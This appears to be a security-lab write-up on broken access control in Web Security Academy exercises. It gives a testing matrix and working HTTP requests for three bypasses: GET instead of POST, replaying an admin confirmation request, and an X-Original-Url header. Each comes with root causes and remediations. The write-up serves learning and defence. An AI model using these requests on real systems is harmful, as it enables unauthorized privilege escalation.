

## Authorization Testing Matrix

| Endpoint                                      | HTTP Method | Role Tested              | Expected Status | Actual Status                   | Flaw Type                                                        |
| --------------------------------------------- | ----------- | ------------------------ | --------------- | ------------------------------- | ---------------------------------------------------------------- |
| `/admin-roles`                                | `POST`      | `wiener` (Standard User) | `401` / `403`   | `401 Unauthorized`              | Access Control Enforced (Baseline)                               |
| `/admin-roles?username=wiener&action=upgrade` | `GET`       | `wiener` (Standard User) | `401` / `403`   | `302 Found` (Upgraded to Admin) | Broken Function-Level Authorization (BFLA) — Method-Based Bypass |
| Lab2 :  /admin-roles                          | POST        | `wiener` (Standard User) | `401` / `403`   | `401 Unauthorized`              | Access Control Enforced (Baseline)                               |
| /admin-roles                                  | `POST`      | `wiener`                 | `401`           | `302`                           | By Copying the admin upgrading user confirmation http request    |
| Lab3 : Inject a Bypass Header                 | `GET`       | `wiener`                 | `403`           | `302`                           | Header Injection via X-Original-Url                              |
|                                               |             |                          |                 |                                 |                                                                  |

---

## Lab 1: Method-Based Access Control Bypass

- **Root Cause:** The application enforced role-based authorization only on `POST /admin-roles`, while the underlying route handler still processed `GET` requests with query parameters without checking whether the session belonged to an administrator.
- **Remediation:** Enforce role checks centrally at the controller/middleware layer regardless of HTTP method, and explicitly restrict state-changing admin routes to `POST` only (returning `405 Method Not Allowed` for all other verbs).

### Blocked Request & Response (Baseline):
#### LAB 1
```http
POST /admin-roles HTTP/1.1
Host: 0a57001d0465f2e687fa436e00b700a2.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Cookie: session=<REDACTED_WIENER_SESSION>

username=wiener&action=upgrade 
```
 ```HTTP Response
 HTTP/1.1 401 Unauthorized
Content-Type: application/json; charset=utf-8
Content-Length: 14

"Unauthorized"
 ```
 
### Bypass Request & Response (Exploit):
```HTTP 
GET /admin-roles?username=wiener&action=upgrade HTTP/1.1
Host: 0a57001d0465f2e687fa436e00b700a2.web-security-academy.net
Cookie: session=<REDACTED_WIENER_SESSION>
```

```HTTP
HTTP/1.1 302 Found
Location: /admin
Content-Length: 0
```

## Lab 2: Multi-Step Access Control Bypass

 **Root Cause:** 
1. the system doesn't check the cookie session so when we take the same http request it doesn't verify if it is an admin or no
    
 **Remediation:** enforce cookie session validation to check if this role allowed to access /admin-roles and block it if it is not  
    
### Bypass Request & Response:

```http
POST /admin-roles HTTP/1.1
Host: 0a960090048eaa8882b5bb9e002200b0.web-security-academy.net
Connection: keep-alive
Content-Length: 45
Cache-Control: max-age=0
sec-ch-ua: "Microsoft Edge";v="159", "Not/A)Brand";v="8", "Chromium";v="159"
sec-ch-ua-mobile: ?0
sec-ch-ua-platform: "Windows"
Upgrade-Insecure-Requests: 1
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36 Edg/159.0.0.0
Origin: https://0a960090048eaa8882b5bb9e002200b0.web-security-academy.net
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Referer: https://0a960090048eaa8882b5bb9e002200b0.web-security-academy.net/admin-roles
Accept-Encoding: gzip, deflate, br, zstd
Accept-Language: en-US,en;q=0.9,ar;q=0.8
Cookie: session=lwTZDmfmJYWtfqCbVYjkRxhrhn0woAiN

action=upgrade&confirmed=true&username=wiener
```
```http
HTTP/1.1 302 Found
Location: /admin
X-Frame-Options: SAMEORIGIN
Content-Encoding: gzip
Connection: close
Content-Length: 0


```
## Lab 3: URL-Based Reverse-Proxy Access Control Bypass

- **Root Cause:** `the system allows a header injection via X-Original-Url`
    
- **Remediation:** `Preventing any injecting attempts and getting the info from the server side `
    
- **Bypass Request:**   
X-Original-Url: /admin/delete`